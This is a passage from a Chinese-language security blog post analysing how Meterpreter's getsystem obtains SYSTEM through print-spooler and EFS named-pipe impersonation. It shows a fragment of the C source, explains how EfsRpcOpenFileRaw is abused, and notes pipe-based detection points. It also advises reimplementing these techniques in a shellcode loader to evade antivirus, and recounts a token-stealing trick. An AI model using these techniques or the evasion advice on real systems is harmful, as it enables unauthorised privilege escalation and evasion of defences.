        // 8. 触发打印机连接
        trigger_printer_connection(cPipeName2);

        // 9. 通知线程终止
        met_api->thread.sigterm(pThread);

        // 10. 等待线程终止
        met_api->thread.join(pThread);

        // 11. 获取线程的退出代码
        dprintf("[ELEVATE] dwResult before exit code: %u", dwResult);
        if (!GetExitCodeThread(pThread->handle, &dwResult)) {
            BREAK_WITH_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler. GetExitCodeThread failed",
                ERROR_INVALID_HANDLE);
        }
        dprintf("[ELEVATE] dwResult after exit code: %u");
    } while (0);

    // 12. 清理资源
    if (pThread) {
        met_api->thread.destroy(pThread);
    }
    if (hSem) {
        CloseHandle(hSem);
    }
    // 13. 返回结果代码
    return dwResult;
}
```

#### OPSEC 操作安全

我们从刚才都阅读源码本身不难看出特征在管道上，我们通过进程监控工具process monitor对msf本身只能看到一堆线程创建和线程退出，这种行为在操作系统中非常频繁对于杀毒来说监控每个线程的特征无疑是非常困难的；如下图，整个提权期间现场创建和网络通信：

![](./images/48.webp)

我们发现spoolsv.exe打印机进程出现的明显的提权特征，命名管道结尾是`\pipe\spoolss`，这是一个不错的地方用来监控提权行为，也许杀毒可以从这入手阻止命名管道的创建，同时我们注意到命名管道存在是时间是如此短暂，在一秒内提权就完成，真是迅速的攻击；（下图文字描述有错误，第一个红框createfile除了创建文件也有打开文件的意思，创建文件发生在msf的线程中）

![](./images/49.webp)

#### 第六种技术 elevate_via_namedpipe_efs

这项技术利用的是PetitPotato中的MS-EFSR(Encrypting File System Remote)协议，通过调用EfsRpcOpenFileRaw方法欺骗lsass.exe进程访问我们的命名管道，我们已经很熟悉了

```c
long EfsRpcOpenFileRaw(
   [in] handle_t binding_h,
   [out] PEXIMPORT_CONTEXT_HANDLE* hContext,
   [in, string] wchar_t* FileName, //这里放我们的恶意管道
   [in] long Flags
 );
```

值得一提的是这项技术原本被微软修复过，但是后面研究人员发现了新的绕过方法，利用了RpcBindingSetAuthInfoW函数重新设置AuthnLevel的值为RPC_C_AUTHN_LEVEL_PKT_PRIVACY，这绕过方法rpc绑定建立的过程中的[msf源码](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe_efs.c)实现也能看到:

![](./images/50.webp)

截至写完文章发表，依然能工作在最新的windows10/11/2019上，对于这种RPC利用微软已经把这类提权的归属于程序预期之中，不属于漏洞，看样子也没打算修复，~~攻击面太多压根修不完~~，应该能用很长时间

让我们最后简要分析一下核心的提权代码：

1. 从os.dwMajorVersion获取信息，不能小于6意味着[Windows Server 2008](https://en.wikipedia.org/wiki/Windows_Server_2008)以前的系统都将无法工作

![](./images/51.webp)

2. 检查`lsarpc`和`efsrpc`两个命名管道是否存在。如果两者都不存在，就会查询EFS服务的状态，根据管道的存在情况和系统版本，选择相应的UUID和命名管道,注释中也解释了Windows Vista 和Server 2008 只支持 `\pipe\lsarpc`

![](./images/52.webp)

3. 准备带有随机字符的命名管道和回调线程

![](./images/53.webp)

4. 触发trigger_efs_connection()函数，到这里漏洞就应该利用成功了

![](./images/54.webp)

5. 深入看一下trigger_efs_connection的工作，传递进来的三个参数分别用于了efs_bind和StubEfsRpcEncryptFileSrv，efs_bind是建立rpc绑定，在rpc调用之前需要拿到ht句柄，再利用存根函数StubEfsRpcEncryptFileSrv去触发身份认证（StubEfsRpcEncryptFileSrv具体实现在rpc服务端内部，这里是看不到源码的）

![](./images/55.webp)

#### OPSEC 操作安全

这类的和之前一样，就不赘述了。

### 更加灵活的提权方案与过去的意外事故

我不由的想起来去年的某个靶场环境，当时和@arui打的一个靶机，有一个溢出的权限提升的CVE只能使用一次，但是我通过cs自带的进程欺骗功能把自己低权限的进程指向了提权溢出进程的pid，从而获得了高权限，我记得没错的话当时还使用steal_token命令，极有可能是exp当时的令牌权限或者句柄权限是允许所有用户的访问的，如果碰上只能打一次的环境，又疲于修改exp可以用这个小技巧尝试一下。

（2025年，补充信息，毫无疑问，这个内核EXP使用的ACCESS_ALL，直接把父进程改过去就集成了SYSTEM了）

回到主题，毫无疑问，大部分的杀毒和日志检测都对msf的提权技术查杀严重，我们可以把这类技术独立出来编写进shellcode加载器里面，这样一上线就是高权限的beacon，根据OPSEC重新实现这部分的技术将会更好规避行为检测。

### 总结

首先我们认识了Windodws访问控制的基本工作原理，之后认识了通过命名管道和RPC调用来获取高权限的令牌的手法，最后分析了6种getsystem源码实现的令牌窃取，还简单探讨了每种技术的OPSEC，了解这幕后的工作原理有助于我们应对更加复杂渗透环境。

彩蛋：d3g6QWdlbnRfMDBzZXZlbg== （欢迎各位大佬交换友链哦）

![](./images/56.webp)

参考资料：

<https://docs.rapid7.com/metasploit/meterpreter-getsystem/>
<https://learn.microsoft.com/en-us/windows/win32/secauthz/about-authorization>
<https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_meterpreter_or_cobaltstrike_getsystem_service_install.yml>
<https://github.com/0xbadjuju/Tokenvator>
<https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/modify-an-object-label>
<https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/named-pipe-client-impersonation>
<https://paper.seebug.org/2090/>
<https://learn.microsoft.com/en-us/shows/defrag-tools/2-process-explorer>
<https://github.com/rapid7/metasploit-framework/pull/14030>
<https://www.tiraniddo.dev/2020/04/sharing-logon-session-little-too-much.html>
<https://windows-internals.com/faxing-your-way-to-system/>
